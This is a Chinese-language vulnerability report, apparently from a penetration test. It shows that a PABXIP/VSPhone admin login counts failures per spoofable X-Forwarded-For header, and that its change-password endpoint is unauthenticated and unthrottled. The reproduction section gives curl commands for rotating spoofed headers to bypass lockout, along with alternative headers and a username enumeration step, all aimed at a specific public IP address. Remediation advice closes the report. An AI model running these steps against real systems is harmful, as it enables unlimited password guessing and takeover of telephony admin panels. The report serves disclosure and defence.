# PABXIP/VSPhone 登录锁定按 X-Forwarded-For 分桶 → 锁定形同虚设

## 结论

`POST /services/rest/login` 的失败计数键 = **请求头 `X-Forwarded-For`**，不是账号、也不是真实源 IP：

- 同一 XFF 连续失败：`tentativasRestantes` 9 → 8 → 7 …（每次递减）
- **换一个 XFF：立即回到 9**（新桶），旧桶继续按自己的进度衰减
- 不带 XFF（平台侧看到真实出口）：直接 `429 {"erro":"MUITAS_TENTATIVAS"}`

⇒ 攻击者每个请求换一个伪造 XFF，就获得无限个「10 次尝试窗口」，账号锁定完全失效。

同时 `PUT /services/rest/login/trocar-senha`（改密）**不需要 token**，且对错误 `senhaAtual`
只回 401、**既无 `tentativasRestantes` 也无 429**：主登录口已被锁死（429）时，改密口仍可连续试口令。

配合同主机 `/recuperarSenha` 的用户名枚举（`admin` 为真实账号），构成对管理后台的无限在线口令猜解面。

## 前置条件

- 目标为 PABXIP/VSPhone（指纹：登录页 title「PABXIP - Login」，含 JSF ViewState / primefaces / omnifaces 资源；
  API 根 `/services/rest`）。
- 公网 443 可达；无需账号、Cookie、Token。
- 建议 python3 原生 socket+ssl 直连（本实例对代理不友好），或 curl 加 `--noproxy '*'`。
  本机挂 HTTP 代理/fake-ip 时**不加 `--noproxy '*'` 会拿到代理页假 200**，是本类第一误报源。

## 复现

### 0) 探测面基线（判断 SSO 与登录口形态）

```bash
H=200.201.219.235
curl -sk --noproxy '*' "https://$H/services/rest/login/sso-check"
# → 200 {"ssoEnabled":true}
```

### 1) 确认无 XFF 时确实会锁（建立基线，别跳过）

```bash
curl -sk --noproxy '*' -D - -o - -X POST "https://$H/services/rest/login" \
  -H 'Content-Type: application/json' \
  -d '{"login":"admin","senha":"admin"}'
# 在已锁窗口内 → HTTP/1.1 429 {"erro":"MUITAS_TENTATIVAS"}
```

### 2) 同 XFF 连发，看计数递减

```bash
for i in 1 2 3; do
  curl -sk --noproxy '*' -X POST "https://$H/services/rest/login" \
    -H 'Content-Type: application/json' -H 'X-Forwarded-For: 198.51.100.7' \
    -d '{"login":"admin","senha":"wrongwrong"}'; echo
done
```

实测：
```
HTTP/1.1 401 {"erro":"CREDENCIAIS_INVALIDAS","tentativasRestantes":9}
HTTP/1.1 401 {"erro":"CREDENCIAIS_INVALIDAS","tentativasRestantes":8}
HTTP/1.1 401 {"erro":"CREDENCIAIS_INVALIDAS","tentativasRestantes":7}
```

### 3) 换 XFF → 新桶，计数瞬间回满（核心判据）

```bash
curl -sk --noproxy '*' -X POST "https://$H/services/rest/login" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 198.51.100.8' \
  -d '{"login":"admin","senha":"wrongwrong"}'
# → 401 {"erro":"CREDENCIAIS_INVALIDAS","tentativasRestantes":9}   ← 新桶

# 再切回旧 XFF，证明是按 XFF 分桶而不是全局重置：
curl ... -H 'X-Forwarded-For: 198.51.100.7' ... 
# → tentativasRestantes: 6（旧桶继续衰减）
```

判据三件套（缺一不可）：① 无 XFF 为 429；② 同 XFF 递减；③ 换 XFF 回满且旧 XFF 仍保持旧值。

### 4) 表单登录口同型

```bash
curl -sk --noproxy '*' -X POST "https://$H/services/rest/login/form" \
  --data 'usuario=admin&senha=wrongwrong'
# 无 XFF → HTTP/1.1 429 {"erro":"MUITAS_TENTATIVAS"}
```

### 5) 改密口不计次（旁路窗口）

```bash
for i in 1 2 3 4 5; do
  curl -sk --noproxy '*' -D - -o - -X PUT "https://$H/services/rest/login/trocar-senha" \
    -H 'Content-Type: application/json' \
    -d '{"login":"admin","senhaAtual":"wrongpass1","novaSenha":"<REDACTED>"}'
done
```

实测 20 次不同错误口令全部：
```
HTTP/1.1 401 {"erro":"CREDENCIAIS_INVALIDAS"}
```
无 `tentativasRestantes` 字段、无 429 —— 而此刻主登录口对同一账号已返回 429。
⇒ 改密口是一条独立的、不受锁定约束的在线口令校验通道。

## 判据小结

| 现象 | 结论 |
|---|---|
| 同 XFF 连发 `tentativasRestantes` 递减 | 计数生效，键是 XFF |
| 换 XFF 后回到 9、旧 XFF 保持 6/7 | 按 XFF 分桶，锁定可绕 |
| 无 XFF → 429 `MUITAS_TENTATIVAS` | 真实出口桶已被锁（基线） |
| PUT `trocar-senha` 恒 401 且无计数无 429 | 改密口独立、不计次，可作为旁路爆破面 |
| `/recuperarSenha` 对 admin 有差异回显 | 用户名枚举，先定真实账号再爆破 |

## 失败/误判的常见原因

- 没带 `--noproxy '*'`：代理页返回 200，误判为「登录成功」或「无锁定」。
- 只测了一个 XFF 就下结论：必须做「换 XFF 回满 + 回切旧 XFF 仍衰减」的双向对照。
- 把 401 `CREDENCIAIS_INVALIDAS` 当认证失败就停：它与 429 的差别才是本漏洞的判据。
- 目标置于反向代理之后时 XFF 可能被覆盖：此时换 `X-Real-IP` / `Client-IP` 或直接 `Forwarded: for=` 再验一遍；
  本例 XFF 直接采信。
- 注意别真改掉 admin 口令：改密口一旦命中会改变目标状态，务必先确认授权并记录原值。

## 影响

- 管理后台口令可无限在线猜解（每请求一个新 XFF 即新窗口），无需分布式 IP。
- 改密口还提供了第二条不计次通道，即使主登录口被锁也能继续校验口令。
- 若命中弱口令即取得话务平台管理权限（可改分机、路由、录音、租户配置）。

## 修复建议

- 失败计数键改为「账号 + 服务端可信源 IP」，**禁止**直接采信客户端可控的 `X-Forwarded-For`
  （仅在可信代理层写入并覆盖）。
- 改密接口必须要求已认证会话/Token，并纳入同一失败计数与限速策略。
- 对 401 与 429 保持一致的响应时延，避免形成计数 oracle。